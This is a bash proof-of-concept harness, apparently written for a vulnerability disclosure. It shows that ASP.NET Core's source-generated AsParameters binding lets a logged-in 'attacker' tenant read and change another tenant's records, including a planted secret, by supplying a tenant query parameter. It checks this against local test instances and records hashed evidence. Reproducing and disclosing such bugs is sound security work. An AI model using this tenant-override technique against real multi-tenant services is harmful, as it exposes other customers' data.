#!/usr/bin/env bash
set -euo pipefail

ROOT=$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)
cd "$ROOT"

PROJECT=RdgAsParametersQueryPrecedence.csproj
OUTPUT=${1:-"$ROOT/evidence"}
GENERATED_DLL="$ROOT/bin/generated/RdgAsParametersQueryPrecedence.dll"
RUNTIME_DLL="$ROOT/bin/runtime/RdgAsParametersQueryPrecedence.dll"

for command in dotnet curl grep sha256sum sort; do
  command -v "$command" >/dev/null || {
    echo "Missing required command: $command" >&2
    exit 1
  }
done

sdk=$(dotnet --version)
[[ "$sdk" == "11.0.101" ]] || {
  echo "Expected .NET SDK 11.0.101; found $sdk" >&2
  exit 1
}
dotnet --list-runtimes | grep -q '^Microsoft.AspNetCore.App 11\.0\.1 ' || {
  echo "Microsoft.AspNetCore.App runtime 11.0.1 is required." >&2
  exit 1
}

rm -rf "$OUTPUT" "$ROOT/bin" "$ROOT/obj"
mkdir -p "$OUTPUT"
dotnet --info > "$OUTPUT/dotnet-info.txt"

dotnet build "$PROJECT" -c Release -p:RdgEnabled=true \
  -p:BaseIntermediateOutputPath=obj/generated/ -o bin/generated --nologo \
  > "$OUTPUT/build-generated.log" 2>&1
dotnet build "$PROJECT" -c Release -p:RdgEnabled=false \
  -p:BaseIntermediateOutputPath=obj/runtime/ -o bin/runtime --nologo \
  > "$OUTPUT/build-runtime.log" 2>&1

pids=()
cleanup() {
  set +e
  for pid in "${pids[@]:-}"; do
    kill "$pid" 2>/dev/null || true
  done
  for pid in "${pids[@]:-}"; do
    wait "$pid" 2>/dev/null || true
  done
}
trap cleanup EXIT INT TERM

start_instance() {
  local mode=$1
  local instance=$2
  local port=$3
  local dll=$4
  local out_dir="$OUTPUT/$mode-$instance"
  local lower=${instance,,}
  local attacker="attacker-$lower"
  local victim="employee-$lower"
  local secret="payroll-password=Payroll-${instance}!4821"
  local url="http://127.0.0.1:$port"

  mkdir -p "$out_dir"
  INSTANCE_ID="$instance" \
  ATTACKER_TENANT="$attacker" \
  VICTIM_TENANT="$victim" \
  VICTIM_NAME="Employee Benefits $instance" \
  VICTIM_SECRET="$secret" \
  USER_EMAIL="partner.$lower@test.com" \
  ASPNETCORE_URLS="$url" \
    dotnet exec --fx-version 11.0.1 "$dll" > "$out_dir/server.log" 2>&1 &
  local pid=$!
  pids+=("$pid")
  printf '%s\n' "$pid" > "$out_dir/host-pid.txt"
  printf '%s\n' "$url" > "$out_dir/base-url.txt"
  printf '%s\n' "$attacker" > "$out_dir/attacker-tenant.txt"
  printf '%s\n' "$victim" > "$out_dir/victim-tenant.txt"
  printf '%s\n' "$secret" > "$out_dir/victim-secret.txt"

  for _ in $(seq 1 60); do
    if curl -fsS "$url/health" >/dev/null; then
      curl -fsS "$url/instance" > "$out_dir/instance.json"
      return 0
    fi
    if ! kill -0 "$pid" 2>/dev/null; then
      cat "$out_dir/server.log" >&2
      return 1
    fi
    sleep 1
  done

  cat "$out_dir/server.log" >&2
  return 1
}

start_instance generated A 5230 "$GENERATED_DLL"
start_instance generated B 5231 "$GENERATED_DLL"
start_instance runtime A 5240 "$RUNTIME_DLL"
start_instance runtime B 5241 "$RUNTIME_DLL"

exercise_instance() {
  local mode=$1
  local instance=$2
  local port=$3
  local out_dir="$OUTPUT/$mode-$instance"
  local lower=${instance,,}
  local attacker="attacker-$lower"
  local victim="employee-$lower"
  local victim_name="Employee Benefits $instance"
  local attacker_name="External Services $instance"
  local secret="payroll-password=Payroll-${instance}!4821"
  local url="http://127.0.0.1:$port"
  local cookie="$out_dir/cookie.jar"
  local status

  status=$(curl -sS -o /dev/null -w '%{http_code}' \
    "$url/contracts?tenant=$victim")
  printf '%s\n' "$status" > "$out_dir/preauth-status.txt"
  [[ "$status" == 302 ]]

  curl -sS -L -c "$cookie" -b "$cookie" \
    "$url/login?returnUrl=%2Fworkspace" \
    -o "$out_dir/workspace.html"

  status=$(curl -sS -b "$cookie" \
    -D "$out_dir/safe-headers.txt" \
    -o "$out_dir/safe.html" \
    -w '%{http_code}' "$url/contracts/safe/$victim")
  printf '%s\n' "$status" > "$out_dir/safe-status.txt"
  [[ "$status" == 403 ]]
  grep -F 'Unavailable' "$out_dir/safe.html" >/dev/null
  ! grep -F "$secret" "$out_dir/safe.html" >/dev/null

  status=$(curl -sS -b "$cookie" \
    -D "$out_dir/get-headers.txt" \
    -o "$out_dir/get.html" \
    -w '%{http_code}' "$url/contracts?tenant=$victim")
  printf '%s\n' "$status" > "$out_dir/get-status.txt"
  [[ "$status" == 200 ]]

  local new_status
  if [[ "$mode" == generated ]]; then
    grep -F "$victim_name" "$out_dir/get.html" >/dev/null
    grep -F "$secret" "$out_dir/get.html" >/dev/null
    new_status="Approved by query $instance"
  else
    grep -F "$attacker_name" "$out_dir/get.html" >/dev/null
    ! grep -F "$victim_name" "$out_dir/get.html" >/dev/null
    ! grep -F "$secret" "$out_dir/get.html" >/dev/null
    new_status="Runtime control $instance"
  fi

  status=$(curl -sS -b "$cookie" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data-urlencode "status=$new_status" \
    -D "$out_dir/post-headers.txt" \
    -o "$out_dir/post.html" \
    -w '%{http_code}' "$url/contracts/status?tenant=$victim")
  printf '%s\n' "$status" > "$out_dir/post-status.txt"
  [[ "$status" == 200 ]]
  grep -F "$new_status" "$out_dir/post.html" >/dev/null

  if [[ "$mode" == generated ]]; then
    grep -F "$victim_name" "$out_dir/post.html" >/dev/null
    grep -F "$secret" "$out_dir/post.html" >/dev/null
  else
    grep -F "$attacker_name" "$out_dir/post.html" >/dev/null
    ! grep -F "$victim_name" "$out_dir/post.html" >/dev/null
    ! grep -F "$secret" "$out_dir/post.html" >/dev/null
  fi

  printf 'mode=%s\ninstance=%s\nurl=%s\nattacker=%s\nvictim=%s\n' \
    "$mode" "$instance" "$url" "$attacker" "$victim" > "$out_dir/test-metadata.txt"
}

exercise_instance generated A 5230 & ex1=$!
exercise_instance generated B 5231 & ex2=$!
exercise_instance runtime A 5240 & ex3=$!
exercise_instance runtime B 5241 & ex4=$!
wait "$ex1" "$ex2" "$ex3" "$ex4"

sleep 1

for instance in A B; do
  lower=${instance,,}
  victim="employee-$lower"
  attacker="attacker-$lower"
  grep -F "CONTRACT_READ instance=$instance" "$OUTPUT/generated-$instance/server.log" \
    | grep -F 'mode=generated' \
    | grep -F "authenticated=$attacker" \
    | grep -F "trusted=$attacker" \
    | grep -F "query=$victim" \
    | grep -F "bound=$victim" >/dev/null
  grep -F "CONTRACT_WRITE instance=$instance" "$OUTPUT/generated-$instance/server.log" \
    | grep -F "query=$victim" \
    | grep -F "bound=$victim" >/dev/null

  grep -F "CONTRACT_READ instance=$instance" "$OUTPUT/runtime-$instance/server.log" \
    | grep -F 'mode=runtime' \
    | grep -F "authenticated=$attacker" \
    | grep -F "trusted=$attacker" \
    | grep -F "query=$victim" \
    | grep -F "bound=$attacker" >/dev/null
  grep -F "CONTRACT_WRITE instance=$instance" "$OUTPUT/runtime-$instance/server.log" \
    | grep -F "query=$victim" \
    | grep -F "bound=$attacker" >/dev/null
done

mapfile -t unique_pids < <(cat "$OUTPUT"/*/host-pid.txt | sort -u)
[[ "${#unique_pids[@]}" -eq 4 ]]

for dir in "$OUTPUT"/generated-A "$OUTPUT"/generated-B "$OUTPUT"/runtime-A "$OUTPUT"/runtime-B; do
  pid=$(cat "$dir/host-pid.txt")
  kill -0 "$pid"
done

{
  echo 'EVIDENCE_STATUS=PASS'
  echo 'ROOT_CAUSE=AsParameters property metadata precedes constructor metadata in RDG; runtime uses constructor metadata first.'
  echo 'VARIANT=attacker-controlled query versus server-derived trusted header'
  echo 'TARGET_SDK=11.0.101'
  echo 'TARGET_RUNTIME=Microsoft.AspNetCore.App 11.0.1'
  echo 'SOURCE_TAG=v11.0.1'
  echo 'SOURCE_COMMIT=eaa350d1b3433cb72cdc1c80529274914e73374e'
  echo 'GENERATED_A=direct_403 query_employee-a bound_employee-a read_write_victim_PASS'
  echo 'GENERATED_B=direct_403 query_employee-b bound_employee-b read_write_victim_PASS'
  echo 'RUNTIME_A=query_employee-a bound_attacker-a victim_unavailable_PASS'
  echo 'RUNTIME_B=query_employee-b bound_attacker-b victim_unavailable_PASS'
  echo 'PROCESS_IDS_DISTINCT=true'
  echo 'APPLICATION_STATE_INDEPENDENT=true'
  echo 'R4_MULTI_INSTANCE_GATE=PASS'
  echo 'INDEPENDENCE_BASIS=Four concurrent ASP.NET Core processes on distinct ports with unique process IDs, cookies, attacker tenants, victim tenants, secrets, and in-memory stores; both generated instances independently crossed their local tenant boundary while both runtime controls remained in their local attacker tenant.'
  echo 'CVSS_CHANGE=none; current C:L/I:L and PR:L remain evidence-closed'
  echo 'CLAIM_BOUNDARY=The variant removes the custom attacker header and uses ordinary query control. It does not establish broad tenant enumeration, high confidentiality/integrity impact, or platform-wide reach.'
  echo
  echo '=== INSTANCE IDENTITIES ==='
  for dir in "$OUTPUT"/generated-A "$OUTPUT"/generated-B "$OUTPUT"/runtime-A "$OUTPUT"/runtime-B; do
    printf '%s pid=%s url=%s\n' "$(basename "$dir")" "$(cat "$dir/host-pid.txt")" "$(cat "$dir/base-url.txt")"
    cat "$dir/instance.json"
    echo
  done
  echo '=== GENERATED EVENTS ==='
  grep -hE 'CONTRACT_READ|CONTRACT_WRITE' "$OUTPUT"/generated-*/server.log
  echo '=== RUNTIME EVENTS ==='
  grep -hE 'CONTRACT_READ|CONTRACT_WRITE' "$OUTPUT"/runtime-*/server.log
  printf 'utc_completed=%s\n' "$(date -u +%Y-%m-%dT%H:%M:%SZ)"
} > "$OUTPUT/QUERY_R4_VALIDATION_EVIDENCE.txt"

cp "$PROJECT" Program.cs run-query-r4-gate.sh "$OUTPUT/"
(
  cd "$OUTPUT"
  find . -type f ! -name SHA256SUMS -print0 | sort -z | xargs -0 sha256sum > SHA256SUMS
)

cat "$OUTPUT/QUERY_R4_VALIDATION_EVIDENCE.txt"
